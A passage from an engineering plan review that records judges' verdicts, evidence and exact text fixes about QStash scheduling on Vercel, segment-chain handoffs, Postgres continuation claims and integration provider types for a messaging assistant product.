- What I checked: `claw-voice/src/agent.py:1-6`, `:100-106` (GPT Realtime on the worker's own `OPENAI_API_KEY`); `claw-voice/livekit.toml` (a LiveKit Cloud agent id) and `fly.toml`; `livekit-token/route.ts:14-25` mints rooms and dispatches; WP19's compose services (5857) and WP85's `docs/self-host.md` topics include no voice service; 9277 keeps cloud voice "Off ... until a bring-your-own path exists", and no WP builds that path. 12292 says only "voice uses the self-hoster's own LiveKit project".
- Reasoning: Correct as stated, with one correction: the worker is deployable to LiveKit Cloud (`livekit.toml`) as well as Fly, so the self-host text must name the service, not necessarily add it to Compose.
- Fix to apply: 12292: replace "voice uses the self-hoster's own LiveKit project" with "voice needs the self-hoster's own LiveKit project and the `claw-voice` worker (Python; `claw-voice/Dockerfile`, deployable to LiveKit Cloud via `livekit.toml` or as a Compose service), documented in `docs/self-host.md` (WP85)"; add `claw-voice` to WP85's `docs/self-host.md` topics. Phone voice on the cloud: owner decision (below).


#### JE-28: Direct `google` and `microsoft` providers have no `ProviderKind` value and no route target

Covers: from F-P3C-4

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 5.5.2 (2677); 11.6 `IntegrationProviderKind` (9421, 9800); `IntegrationRoute` (9435-9439); 13.6.3 (13434); WP92 (13661); 13.9 (13703-13755)
- What I checked: 2677 `type ProviderKind = "composio" | "mcp" | "apikey" | "pipedream" | "nango"`; `IntegrationRoute.accountId` is an `IntegrationAccount` id or null for Composio (9436); 13.9 changes only `IntegrationConnection.provider` (a string) and `InboundEvent.source`; WP92 adds `google` to `INTEGRATION_PROVIDERS` (13661).
- Reasoning: The swap control and `AssistantAction.provider` have nothing to point at for a direct provider.
- Fix to apply: as the reviewer proposed: 2677 comment gains "P4: google, microsoft"; 13.9 enum row adds `IntegrationProviderKind + google microsoft` (migration `_m7_integrations`); 13.6.3 states that a direct provider has one `IntegrationAccount(kind = google | microsoft)` per instance as the route target while `IntegrationConnection` holds per-account tokens.


#### JE-29: "The push-permission rule is attributed to the wrong guideline"

Covers: from F-P3C-5

- Verdict: REJECT
- Severity (judged): n/a
- Category: correctness
- Plan location: 12.5.2 line 12126 ("no feature locked behind push permission (same guideline)", where the same guideline is 5.1.2(i))
- What I checked: https://developer.apple.com/app-store/review/guidelines/ 5.1.2(i) contains, verbatim, "Your app may not require users to enable system functionalities (such as push notifications, location services, tracking) in order to access functionality". 4.5.4 also says push "must not be required for the app to function".
- Reasoning: The plan's attribution is correct; the reviewer missed the sentence in 5.1.2(i). 4.5.4's other clause (no sensitive information in push) is already met by N6's sealed payloads.
- Fix to apply: none (optional: cite 4.5.4 next to N6).


#### JE-30: The iOS action-tap UNVERIFIED can be narrowed with Expo's matrix

Covers: from F-P3C-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): info
- Category: feasibility
- Plan location: 12.5.3 line 12146; seal-key note 12143
- What I checked: https://docs.expo.dev/push-notifications/what-you-need-to-know/ lists `NotificationResponseReceivedListener` for iOS in the foreground, background and terminated states (Android terminated: the JS task only); https://docs.expo.dev/versions/latest/sdk/notifications/: "Only on Android, the task also runs in response to a notification action tap when the app is backgrounded or terminated", and it does not document what `opensAppToForeground: false` does on iOS. The bearer stays `WHEN_UNLOCKED` (plan 12143; `mobile/src/lib/secure-store.ts` uses the default).
- Reasoning: The reviewer's "iOS launches the app in the background to deliver the response" is not in Expo's docs, so the UNVERIFIED narrows but stays.
- Fix to apply: 12146: replace "whether iOS delivers such a tap to JavaScript is UNVERIFIED" with "Expo lists `NotificationResponseReceivedListener` for iOS in background and terminated states (what-you-need-to-know); whether a non-foreground action tap runs it without opening the app is UNVERIFIED, and on a locked iPhone the `WHEN_UNLOCKED` bearer is unreadable anyway (12143)".

## Round 2 appendix: every verdict with its evidence

Grouped by judge. The judges worked with provisional numbers that the plan does not use; read them through this mapping:

- Owner questions: O12 = O10, O13 = O11, O14 = O12, O15 = O13, O16 = O14. O7-O9 are unchanged.
- Appendix B rows: 40 = 36, 42 = 37, 43 = 38, 44 = 39, 45 = 40, 46 = 41, 47 = 42, 48 = 43.
- Judge R2-A's rows "36-42 proposed by `v31.md`" are the reviewer's own proposals. JR2A-25 rules on each of them.


### Judge R2-A: runtime, QStash, agent passes and the round-1 additions


#### JR2A-1: QStash is live in production; the canonical corrected statements

Covers: from F-RT-1; merged: F-V31-9, F-V31-16 rows 13, 3785-3808, 13608, 14071, F-MEM-12 (its QStash facts)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: contradicted
- Plan location: memo 13, 18; section 2 table 205, 213; 3 intro 389; 3.5 576; 3.10 832; 4.1 905; D20 117; 5.1 1045; 5.3 1545; 5.4.2 2135; 7.1 3441; 7.8 3785 and table T rows 1, 2, 5, 17, 18 (3791-3808); 10 intro 4630; WP11 5658; 10.12 7156, 7173; 11 7305, 7586, 8087; 12 11107; 13.10 13614; 14.4 14071; 15 14091.
- What I checked: `docs/sdr-go-live.md:17` (fires "within a second of the minute" through QStash, 2026-10-30); `docs/sdr-tasks.md:92` (QStash in the production logs; the 14:00 UTC sweep "stays on as the backstop"); `git show 485cbf6` (a dedup-id collision made SDR 1 miss every run on 2026-11-03 and wait for the sweep, which proves production fires are QStash's); `src/server/clients/qstash.ts:30-32`, `:44-102`, `:172-186`; `src/server/cron/dispatch.ts:17-29` (the 23-hour lookahead is 0 when QStash is enabled); `src/server/assistant/brief/schedule.ts:79` (`exactTiming = isQstashEnabled()`); `src/app/api/cron/trustclaw/route.ts:217-237` (chain-heal); `vercel.json` (one daily `/api/cron/trustclaw`). I grepped all 155 plan lines that mention QStash and every "no QStash" / "production today" sentence.
- Reasoning: The plan states in 20 places that production has no QStash; since 2026-10-30 it does. **Facts that change:** (1) every job kind (prompt jobs, the brief, the smoke break, the space night) fires at its minute, and the brief's settings already say so; (2) the chat, cron and Telegram segment handoffs are QStash deliveries (WhatsApp's and the cron queue's are still direct self-calls); (3) the 14:00 UTC sweep is now only the backstop: it re-arms orphaned one-shots and reclaims stale locks, so a lost fire or an undeliverable handoff waits until 14:00 UTC (the SDR 1 miss). **Facts that do not change:** production still routes nothing to the worker; the deletion tombstone's final purge and the M2 expiry backstop still run only at the daily sweep, because nothing schedules them on QStash yet (O7); Sources still sync once a day. The design choices this makes optional are JR2A-3.
- Fix to apply:
  1. anchor «**What has shipped.** Production runs on Vercel Hobby with no worker queue and no QStash, and the Assistant gate admits only the owner (owner, 2026-10-21).» → replace with «**What has shipped.** Production runs on Vercel Hobby with no worker queue, and the Assistant gate admits only the owner (owner, 2026-10-21). Since 2026-10-30 production also runs QStash (Upstash): every scheduled job fires at its minute through `/api/cron/qstash`, the chat, cron and Telegram segment handoffs are QStash deliveries (`147d95d`; `src/server/clients/qstash.ts:172-186`), and the 14:00 UTC sweep is the backstop (`docs/sdr-go-live.md:17`).»
  2. anchor «that runs in the thread at the daily sweep (14:00 UTC);» → replace with «that runs in the thread at its chosen minute through QStash in production (since 2026-10-30), and at the daily sweep (14:00 UTC) on a deployment without QStash or the worker;»
  3. anchor «runs in the Assistant thread at the daily sweep, 14:00 UTC» → replace with «runs in the Assistant thread at its chosen minute through QStash (production since 2026-10-30), or at the daily sweep, 14:00 UTC, without it»
  4. anchor «production on Vercel Hobby with no worker queue and no QStash, long runs chained through four `/continue` routes» → replace with «production on Vercel Hobby with QStash and no worker queue, long runs chained through four `/continue` routes (three of them handed off through QStash, `147d95d`)»
  5. anchor «Production runs on Vercel Hobby with no worker queue and no QStash, so every scheduled job, the brief included, fires at one daily sweep at 14:00 UTC;» → replace with «Production runs on Vercel Hobby with QStash and no worker queue, so every scheduled job, the brief included, fires at its minute, and the daily sweep at 14:00 UTC is the backstop (since 2026-10-30, `docs/sdr-go-live.md:17`);»
  6. anchor «Production has no QStash (owner, 2026-10-21), so every user job and every brief fires once a day near 14:00 UTC; the brief's UI says so (3.2).» → replace with «Production has run QStash since 2026-10-30 (`docs/sdr-go-live.md:17`; `docs/sdr-tasks.md:92`), so every user job and every brief fires at its minute, and the sweep claims only jobs already due (its 23-hour lookahead is off wherever QStash or the worker runs, `src/server/cron/dispatch.ts:17-29`). On a Vercel deployment with neither, every job fires at the daily sweep, and the brief's UI says so (3.2).»
  7. anchor «QStash (Upstash) carries prompt-job one-shots and Radar's schedules where it is configured (`src/server/clients/qstash.ts:22-26`, `src/server/radar/config.ts:257`); production has none.» → replace with «QStash (Upstash) carries every job's one-shot fire, the chat, cron and Telegram segment handoffs (`publishSelfPost`, `src/server/clients/qstash.ts:172-186`) and Radar's schedules (`src/server/radar/config.ts:314-330`) where it is configured; production has run it since 2026-10-30, through the account's regional endpoint `QSTASH_URL` (`qstash.ts:22`, `src/env.ts:71`).»
  8. anchor «1 · M2 (the worker and its queue Redis in production as the timer for Undo and exact-time briefs, D20, D28, D38)» → replace with «1 · M2 (the worker and its queue Redis in production as the timer for Undo, D20, D28, O8; exact-time briefs already fire through QStash in production, D38)»
  9. anchor «Production routes nothing to the worker today (no `WORKER_QUEUE_ENABLED`, no QStash; owner, 2026-10-21), and whether a Fly machine is deployed is UNVERIFIED.» → replace with «Production routes nothing to the worker today (no `WORKER_QUEUE_ENABLED`; owner, 2026-10-21), and whether a Fly machine is deployed is UNVERIFIED. Since 2026-10-30 production runs QStash, which fires every job at its minute and carries the chat, cron and Telegram segment handoffs (`147d95d`; `docs/sdr-go-live.md:17`).»
  10. anchor «A minute-level scheduler, the BullMQ worker (QStash optional on the cloud), is required for M2 sends (the 30-second Undo),» → replace with «On Vercel, QStash fires jobs and briefs at their minute (production since 2026-10-30); the BullMQ worker is required for M2 sends (the 30-second Undo; owner, O8),»
  11. anchor «every Phase 2 timer (tick, wakes, waits), briefs at the exact chosen time, and on a self-hosted instance, which has no Vercel cron.» → replace with «every Phase 2 timer (tick, wakes, waits), briefs at the exact chosen time where QStash is absent, and on a self-hosted instance, which has no Vercel cron.»
  12. anchor «On Hobby without QStash the only timer is the daily sweep (`vercel.json`, `0 14 * * *`). |» → replace with «On Hobby without QStash the only timer is the daily sweep (`vercel.json`, `0 14 * * *`); with QStash, Hobby has delayed one-shots and minute schedules (https://upstash.com/docs/qstash/features/delay), which production uses for job fires. |»
  13. anchor «| Production runs on Vercel Hobby with no worker queue and no QStash (owner, 2026-10-21). Segmentation removed the duration reason for the worker; it provides no timer. |» → replace with «| Production runs on Vercel Hobby with no worker queue (owner, 2026-10-21) and, since 2026-10-30, with QStash for job fires and segment handoffs (`147d95d`). Segmentation removed the duration reason for the worker; it provides no timer. |»
  14. anchor «but production routes nothing to it: there is no `WORKER_QUEUE_ENABLED` and no QStash (owner, 2026-10-21),» → replace with «but production routes nothing to it: there is no `WORKER_QUEUE_ENABLED` (owner, 2026-10-21); since 2026-10-30 production runs QStash, so the brief fires at its minute and segment handoffs are QStash deliveries (`147d95d`),»
  15. anchor «Production runs on Vercel Hobby with no worker and no QStash (owner, 2026-10-21), and M1 must run there;» → replace with «Production runs on Vercel Hobby with no worker (owner, 2026-10-21) and with QStash since 2026-10-30, and M1 must run there;»
  16. anchor «production sets neither flag nor QStash (owner, 2026-10-21) | There is no timer under a day on Hobby: no Undo window, no exact-time brief |» → replace with «production sets neither flag (owner, 2026-10-21) but has run QStash since 2026-10-30 | Without QStash there is no timer under a day on Hobby; with it, job fires and the brief are exact, and only M2's Undo waits for the worker (D15, O8) |»
  17. anchor «(production today, any Vercel-only deployment)» → replace with «(production today, which has QStash but no worker, and any Vercel-only deployment)»
  18. anchor «(1) **degrades** to a step run from `after()` or the daily sweep, with its latency stated in the UI or the docs» → replace with «(1) **degrades** to a step run from `after()`, a QStash one-shot where QStash is configured (production since 2026-10-30), or the daily sweep, with its latency stated in the UI or the docs»
  19. anchor «| The tick's brief step, or a QStash one-shot | Degrades: the daily sweep (14:00 UTC, ±59 min on Hobby); the UI promises the sweep's hour |» → replace with «| The tick's brief step, or a QStash one-shot | With QStash (production): a QStash one-shot at its window. Without QStash: degrades to the daily sweep (14:00 UTC, ±59 min on Hobby); the UI promises the sweep's hour |»
  20. anchor «| Degrades: the execute route re-dispatches the job once after 120 s (WP10), then the day is skipped as `brief_busy` |» → replace with «| With QStash (production): re-published 5 minutes later. Without QStash: the execute route re-dispatches the job once after 120 s (WP10), then the day is skipped as `brief_busy` |»
  21. anchor «| Degrades: the next daily sweep, up to about 24 h later; the deletion dialog says so |» → replace with «| Degrades: the next daily sweep, up to about 24 h later, unless a QStash one-shot at `purgeAfter` runs it where QStash is configured (owner, O7); the deletion dialog states the latency the deployment keeps |»
  22. anchor «| QStash only, where configured (`src/server/radar/config.ts:329` at `bb9c90c`) | The Vercel crons `/api/radar/scan` (daily) and `/api/radar/roster` (weekly) |» → replace with «| QStash only, where configured (`src/server/radar/config.ts:318-330`) | QStash every 10 minutes wherever QStash is configured, production included, once the scan route has installed the schedule (`src/server/radar/schedules.ts:32-60`, `src/app/api/radar/scan/route.ts:69`); otherwise the Vercel crons `/api/radar/scan` (daily) and `/api/radar/roster` (weekly) |»
  23. anchor «| The daily sweep at 14:00 UTC (`src/server/office/smoke-break/job.ts:9-10` at `bb9c90c`) |» → replace with «| QStash at 04:00 local where configured (production since 2026-10-30), otherwise the daily sweep at 14:00 UTC (`src/server/office/smoke-break/job.ts:7-10`); each space's night (`office_space_smoke_break`, 04:30 in the space owner's timezone, `src/server/office/spaces/smoke-break-job.ts:13-14`) runs the same way |»
  24. anchor «| 19 | Any timer on a self-hosted instance | 6.11, WP16 | 60 s | `cron_sweep` on the worker | Not applicable: a self-hosted instance requires the worker (D20) |» → insert after (a blank line, then a paragraph): «The last column is a Vercel deployment without the worker. Where QStash is configured, as in production since 2026-10-30, rows 1, 2, 16, 17 and 18 run at their minute through QStash with the daily sweep as backstop, and every chat, cron and Telegram segment handoff is a QStash delivery (D18); rows 5 and 10 move onto QStash one-shots only if the owner says so (O7, O8). A Vercel deployment with neither QStash nor the worker also loses every long run after about five segments (`147d95d`).»
  25. anchor «Production today is Vercel Hobby with no worker queue and no QStash (owner, 2026-10-21), so M1 is built to run there:» → replace with «Production today is Vercel Hobby with no worker queue (owner, 2026-10-21) and, since 2026-10-30, QStash for job fires and segment handoffs, so M1 is built to run there:»
  26. anchor «(production today, and any deployment without the worker)» → replace with «(any deployment without the worker, production included until O7 puts the purge on a QStash one-shot at `purgeAfter`)»
  27. anchor «Production today is Vercel Hobby with no worker queue and no QStash, and the Assistant gate admits only the owner (owner, 2026-10-21).» → replace with «Production today is Vercel Hobby with no worker queue, and the Assistant gate admits only the owner (owner, 2026-10-21); since 2026-10-30 it runs QStash for job fires and segment handoffs (`147d95d`).»
  28. anchor «Dogfood the brief (at the daily sweep), Telegram and WhatsApp in the thread» → replace with «Dogfood the brief (at its window through QStash), Telegram and WhatsApp in the thread»
  29. anchor «Production runs on Vercel Hobby with no worker queue and no QStash (owner, 2026-10-21), and Phase 2's timers need the worker that M2 brings to production (D20).» → replace with «Production runs on Vercel Hobby with no worker queue (owner, 2026-10-21) and with QStash since 2026-10-30, and Phase 2's timers need the worker that M2 brings to production (D20).»
  30. anchor «production today runs on Vercel Hobby with no worker and no QStash (owner, 2026-10-21), so no calendar write can run there before M2.» → replace with «production today runs on Vercel Hobby with no worker (owner, 2026-10-21) and with QStash, which never executes a write (D15, O8), so no calendar write can run there before M2.»
  31. anchor «The worker exists, but production routes nothing to it and has no QStash (owner, 2026-10-21); its only producer is the cron execute route.» → replace with «The worker exists, but production routes nothing to it (owner, 2026-10-21), and production has run QStash since 2026-10-30 for job fires and segment handoffs; the worker's only producer is the cron execute route.»
  32. anchor «Production runs on Vercel Hobby with no worker queue and no QStash (owner, 2026-10-21). Browser-as-user, browser submits» → replace with «Production runs on Vercel Hobby with no worker queue (owner, 2026-10-21) and with QStash since 2026-10-30. Browser-as-user, browser submits»
  33. anchor «| QStash, optional: production has none (owner, 2026-10-21); a deployment that uses it publishes to `${NEXT_PUBLIC_APP_URL}/api/cron/qstash` (`qstash.ts:26`) |» → replace with «| QStash: production has run it since 2026-10-30 for job fires, which publish to `${NEXT_PUBLIC_APP_URL}/api/cron/qstash` (`qstash.ts:34-36`), and for segment handoffs, which publish to `selfUrl(path)` (`:179`) |»
  34. anchor «Production is Vercel Hobby with no QStash and `WORKER_QUEUE_ENABLED` unset.» → replace with «Production is Vercel Hobby with QStash (since 2026-10-30: job fires and segment handoffs, `147d95d`) and `WORKER_QUEUE_ENABLED` unset, and its Redis is unusable (CLAUDE.md; O9).»
  35. anchor «| Vercel Hobby has no timer under a day: no exact-time brief, no Undo window | Certain / medium | The brief runs at the daily sweep and the UI says so (D38); the worker is required for M2 (D20) |» → replace with «| Vercel Hobby has no timer under a day without QStash: no exact-time brief, no Undo window, and long runs end after about five segments (`147d95d`) | Certain without QStash; production has had QStash since 2026-10-30 / medium | QStash fires jobs and briefs at their minute and carries segment handoffs; the daily sweep is the backstop and the UI says when it is the only timer (D38); the worker is required for M2 sends (D20, O8) |»


#### JR2A-2: On Vercel a long run needs QStash or the worker; QStash is a dependency, not an option

Covers: from F-RT-2; merged: F-V31-9 (its reverse point)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: feasibility
- Plan location: D18 115; 5.1.3 1094; 5.3.8 1840, 1848; 5.3 step 5 1974; 7.8 mechanism table 3787; 7.16 4075; 9.1 4534; AC "M1 without a worker" 2059; 12 11184; 13 13425; Q50 13441.
- What I checked: `git show 147d95d` (message: Vercel ends a chain of self-invocations with 508 `INFINITE_LOOP_DETECTED` "after a few hops"; a 16-minute chat run died at its fifth segment; a cron job failed the same way on 2026-10-29); `src/server/clients/qstash.ts:163-186` (`publishSelfPost`, false when QStash is off, then the caller falls back to the direct call); `src/app/api/chat/drive-run.ts:262-280`, `src/server/cron/run-single-job.ts:516-543`, `src/app/api/telegram-webhook/telegram-segment.ts:278-289` (QStash first); `src/app/api/channels/whatsapp/whatsapp-segment.ts:181` and `src/server/cron/dispatch.ts:72` (still direct `fetch(selfUrl(...))`); `runCronJobNow.ts:61` and `dispatch-now.ts:31` are single hops from a user request, not chains. `grep QSTASH cli/src README.md` finds nothing: the deploy CLI configures no QStash. The exact hop limit is not documented by Vercel (UNVERIFIED; the commit's observation is the evidence).
- Reasoning: D18's "no new machinery" and Q50's "optional exact-time timer" are true only with QStash on every Vercel handoff; WP75 and 1974 are about job fires where the worker runs and stay valid, but on Vercel the web and channel chains still hand off through `/continue` routes even when a worker exists (table T's mechanism row), so QStash cannot be retired there. Fly (13.x) is off Vercel and unaffected. The two remaining direct chains (WhatsApp, the cron queue) belong in Phase 0. The owner's SDR adds a concrete stake (JR2B-32): its weekday fires reach production through QStash (`docs/sdr-tasks.md:92`), so removing QStash would also collapse them into the 14:00 UTC sweep.
- Fix to apply:
  1. anchor «Segment chains already run every surface on Vercel Hobby for up to 30 segments (`run-segments.ts:15-20`), so the background needs no new machinery in Phase 1.» → replace with «Segment chains already run every surface on Vercel Hobby for up to 30 segments (`run-segments.ts:15-20`) because each chat, cron and Telegram handoff is a QStash delivery (`147d95d`); Vercel ends a chain of direct self-calls with 508 `INFINITE_LOOP_DETECTED` after a few hops, so on Vercel QStash or the worker is required for long runs. With Phase 0 moving WhatsApp's handoff and the cron queue's dispatch onto QStash too (9.1), the background needs no new machinery in Phase 1.»
  2. anchor «1. Segment chains made Vercel enough for long runs: up to 30 segments, about 2 hours (`run-segments.ts:19-20`). They did not give it a timer.» → replace with «1. Segment chains made Vercel enough for long runs, up to 30 segments, about 2 hours (`run-segments.ts:19-20`), but only with an external handoff: Vercel ends a chain of direct self-calls with 508 `INFINITE_LOOP_DETECTED` after a few hops (a chat run died at its fifth segment, `147d95d`), so on Vercel each handoff is a QStash delivery (`publishSelfPost`, `src/server/clients/qstash.ts:172-186`). They did not give it a timer.»
  3. anchor «| no | optional | **Optional on the cloud** for exact-window briefs and legacy prompt jobs; never executes a send |» → replace with «| no | optional | **Required on Vercel** for segment chains past about five segments (`147d95d`), and the minute timer for job fires and briefs there; never executes a send (O8) |»
  4. anchor «QStash is not a blocker. With it configured (`isQstashEnabled()`, `src/server/clients/qstash.ts:21-23`) prompt jobs and the brief fire at their exact minute» → replace with «QStash is not a blocker for Assistant mode, but on Vercel it is required for long runs: without it a segment chain ends with 508 after about five segments (`147d95d`), so readiness reports a `qstash` warning on a Vercel deployment without the worker, and the deploy CLI, which sets no `QSTASH_*` variable today, asks for it (WP19). With it configured (`isQstashEnabled()`, `src/server/clients/qstash.ts:30-32`; production since 2026-10-30) prompt jobs and the brief fire at their exact minute»
  5. anchor «| Long runs (segment chains) [shipped] | Cron chains in-process (`continueInline`); web and channel chains through their `/continue` routes | Every chain through its `/continue` route |» → replace with «| Long runs (segment chains) [shipped] | Cron chains in-process (`continueInline`); web and channel chains through their `/continue` routes, handed off through QStash on Vercel | Every chain through its `/continue` route, handed off through QStash on Vercel (chat, cron and Telegram since `147d95d`, WhatsApp from Phase 0); without QStash a Vercel chain ends after about five segments |»
  6. anchor «**Segment chains depend on self-calls.** Each handoff is an HTTP request to the app's own URL with a 20 s timeout; a failed handoff ends the chain with a notice and is never retried automatically.» → replace with «**Segment chains depend on QStash on Vercel.** With QStash on, the chat, cron and Telegram handoffs are QStash deliveries, retried at most twice and fenced by the continue routes' claim checks (`147d95d`); without it each handoff is a request to the app's own URL with a 20 s timeout, and Vercel ends such a chain with 508 after a few hops. A failed direct handoff ends the chain with a notice; an undeliverable QStash handoff is settled by a failure callback (7.5).»
  7. anchor «| Q50 | **QStash.** Production has no QStash (owner, 2026-10-21), and after WP75 worker deployments do not use it.» → replace with «| Q50 | **QStash.** Production has run QStash since 2026-10-30 for job fires and segment handoffs (`147d95d`), and after WP75 worker deployments do not use it for prompt jobs.»
  8. anchor «Removal leaves Vercel deployments without the worker on the daily sweep only | Keep QStash as the optional exact-time timer for those deployments (D20) | Kept |» → replace with «Removal would leave Vercel deployments without the worker on the daily sweep only and end every long run on Vercel after about five segments (`147d95d`) | Keep QStash: required on Vercel for segment handoffs, worker or not, and the exact-time timer of deployments without the worker (D18, D20) | Kept |»
  9. anchor «- **Removing QStash.** Vercel deployments without the worker keep QStash as the optional exact-time timer (Q50, D20).» → replace with «- **Removing QStash.** Not on Vercel: every Vercel deployment keeps QStash for segment handoffs, worker or not, and deployments without the worker keep it as the exact-time timer (Q50, D18, D20).»
  10. anchor «the cron runner stays and QStash is kept as the optional exact-time timer of deployments without the worker (AE20, Q50).» → replace with «the cron runner stays and QStash is kept on Vercel as the segment-handoff transport and as the exact-time timer of deployments without the worker (AE20, Q50).»
  11. anchor «legacy prompt jobs become single-step task routines delivered through `routeNotification` (WP75), after which no user job uses QStash;» → replace with «legacy prompt jobs become single-step task routines delivered through `routeNotification` (WP75), after which no user job's fire uses QStash where the worker runs (web and channel handoffs on Vercel still do, D18);»
  12. anchor «explicit BullMQ options (`lockDuration`, `maxStalledCount: 0`; `src/server/clients/job-queue.ts:132-138`); a worker boot self-check.» → insert after, as a new bullet on the next line: «- WhatsApp's segment handoff (`src/app/api/channels/whatsapp/whatsapp-segment.ts:181`) and the cron queue's next-job dispatch (`src/server/cron/dispatch.ts:72`) publish through `publishSelfPost` like the chat, cron and Telegram handoffs, so no chain on Vercel is a series of direct self-calls (`147d95d`).»
  13. anchor «Given a deployment with no worker and no QStash, Then Assistant mode can be enabled,» → replace with «Given a deployment with no worker and no QStash, Then readiness shows the `qstash` warning for long runs on Vercel, Assistant mode can be enabled,»


#### JR2A-3: What QStash makes optional: the Hobby backstop and the worker-only executor become owner decisions

Covers: from F-RT-4, F-RT-5; merged: F-V31-14 (d), F-MEM-12 (its D20 and WP11 proposals)

- Verdict: OWNER-DECISION
- Severity (judged): Medium
- Category: owner-decision
- Plan location: D15 112; D20 117; 5.3.8 #4 1851; Appendix row 16 of 5.5 2678; WP24; Q18 14030; O7 14065.
- What I checked: `src/server/clients/qstash.ts:272-321` (`publishQstashMessage` already takes `notBefore`), `:206-233` (`upsertQstashSchedule`); `src/app/api/cron/qstash/route.ts:23-76` (signature-verified delivery with an atomic claim, the pattern a delayed executor would reuse); Upstash delay, retry, callback and pricing pages (fetched 2026-11-03). O7's text and recommendation (14065); D15's "Only the worker executes" (112); Q18 (14030).
- Reasoning: Three things the plan presents as necessities are now choices. (a) The Hobby backstop (O7): a QStash one-shot at `purgeAfter` would bring the deletion purge from "within a day" to minutes, and O7's two options (one sweep, more `vercel.json` entries) omit it, so O7 is **changed, not moot**: production now has QStash, but nothing puts the backstops on it. (b) M2's executor: a 30-second Undo could be a delayed, signature-verified delivery to a Vercel route, the ledger's conditional claim absorbing at-least-once delivery; D15 and D20 justify worker-only partly by "Hobby has no timer under a day", which is no longer the whole reason, but self-host parity (D32, no QStash there), one tested execution path, and keeping a third party that holds a bearer away from sends still hold. (c) Q18's queue Redis and two Fly machines follow from (b). None of these overrules a recorded answer, so the plan records the questions (O7 restated, O8) with recommendations; it does not pick.
- Fix to apply:
  1. anchor «| O7 | **Backstop cadence on Vercel Hobby.** Without the worker, the expiry backstop and the deletion tombstone's final purge run at the one daily sweep» → replace the whole line with the O7 row given under "Owner decisions surfaced".
  2. Insert the O8 row given under "Owner decisions surfaced" as a new line right after the O7 row.
  3. anchor «Only the worker executes; no request, `after()` callback or model loop calls the executor,» → replace with «Only the worker executes (owner, O8); no request, `after()` callback or model loop calls the executor,»
  4. anchor «Vercel Hobby has no timer under a day (`vercel.json`, `0 14 * * *`), so the Undo window needs the worker.» → replace with «Without QStash, Vercel Hobby has no timer under a day (`vercel.json`, `0 14 * * *`); with QStash a delayed delivery could time the Undo, but the executor stays on the worker (owner, O8).»
  5. anchor «4. Assistant timers stay off QStash's budget: Free is 1,000 messages a day, and Radar's tick schedule alone takes 144 of them where QStash is configured (`src/server/radar/config.ts:268`).» → replace with «4. QStash's budget is already spent in production on every job fire, every segment handoff and each of their retries, plus 144 messages a day for Radar's tick where its schedule is installed (`src/server/radar/config.ts:318-330`); Free is 1,000 messages a day and each retry is billed (https://upstash.com/pricing/qstash, fetched 2026-11-03). Assistant one-shots (the brief, its busy defer, the tombstone purge) may use it (O7); sends never do (D15, O8).»


#### JR2A-4: Phase 0's fail-closed Redis claims would end every Telegram and WhatsApp chain on production, which has no usable Redis

Covers: from F-RT-3

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: reliability
- Plan location: WP3 0.11 5108; AC0.9 4755; 9.1 4521; 4.0 table 1429; 5.3 table 1588; 7.8 3723; table I 6964; 10.10 7067.
- What I checked: `src/server/clients/redis.ts:195-202`, `:267-284` (`claimTelegramUpdate` and `claimTelegramContinuation` return `true` without Redis), `:335` (`claimWhatsAppContinuation`); `src/app/api/telegram-webhook/continue/route.ts:58-64` (a refused claim answers 409); `src/app/api/channels/whatsapp/continue/route.ts:63`; CLAUDE.md ("prod Redis has been unusable, so the DB marker is what works"); `prisma/schema.prisma:525-537` (`assistant_inbound_event`, unique `(source, externalId)`); plan 8650 (C1 already plans Telegram rows in that table for Phase 2). Telegram answers 503 in production today (14.4), so nothing breaks yet; it would the day Telegram or WhatsApp is configured.
- Reasoning: Failing closed on a missing Redis refuses segment 2 of every chain where Redis is absent or broken, and with QStash the 409 is retried twice and then dropped silently. The reviewer's fix (every channel takes the conversation run claim) changes supersede semantics and pulls D7 forward; a Postgres one-time claim gives exactly what 0.11 promises ("never admitted without its one-time claim") with no Redis and no new semantics. Redis stays a fast path.
- Fix to apply:
  1. anchor «return `false` when Redis is not configured, so a continuation is never admitted» → replace the whole line with «- Telegram and WhatsApp continuations take a one-time claim in Postgres: the continue routes insert one row per update or message and segment into `assistant_inbound_event` (source `telegram_segment` or `whatsapp_segment`, `externalId` `<id>:<segment>`, `senderId` the chat or sender id; unique on `(source, externalId)`, `prisma/schema.prisma:535`) and answer 200 without starting a segment on a duplicate, so a QStash retry ends there. `claimTelegramContinuation` and `claimWhatsAppContinuation` (`src/server/clients/redis.ts:267-284`, `:335-349`) stay as a fast path in front of it. Production has no usable Redis (CLAUDE.md), so a Redis-only claim that failed closed would end every Telegram and WhatsApp chain at its first handoff.»
  2. anchor «Given Redis is not configured, When a Telegram or WhatsApp continue request arrives, Then the segment claim fails closed and no segment starts.» → replace with «Given Redis is not configured, When the same Telegram or WhatsApp continue request arrives twice, Then the Postgres claim admits the first, answers 200 to the second without starting a segment, and a chain of three segments completes.»
  3. anchor «and the Redis segment claims of Telegram and WhatsApp stop admitting a continuation when Redis is absent (`src/server/clients/redis.ts:267-284`).» → replace with «and the Telegram and WhatsApp segment claims are taken once in Postgres, with Redis as a fast path, so a continuation is admitted once with or without Redis (`src/server/clients/redis.ts:267-284`; WP3 0.11).»
  4. anchor «no continuation admitted without Redis |» → replace with «one Postgres claim per continuation, with or without Redis |»
  5. anchor «the Redis segment claims of Telegram and WhatsApp stop admitting a continuation when Redis is absent;» → replace with «the Telegram and WhatsApp segment claims move to Postgres, with Redis as a fast path;»
  6. anchor «the Redis segment claims refuse a continuation when Redis is absent;» → replace with «the Telegram and WhatsApp segment claims are taken once in Postgres, Redis being a fast path;»
  7. anchor «continuation claims fail closed without Redis» → replace with «continuation claims are taken once in Postgres, with or without Redis»
  8. anchor «one-time Redis claims per Telegram and WhatsApp segment, failing closed without Redis;» → replace with «one-time Postgres claims per Telegram and WhatsApp segment, with Redis as a fast path;»


#### JR2A-5: The plan relies on an app Redis that production does not have

Covers: from F-RT-11

- Verdict: OWNER-DECISION
- Severity (judged): Medium
- Category: feasibility
- Plan location: WP8 5546; 9.1 4509; WP0 0.6 5058; 6.9 3359; 5.3.14 1980.
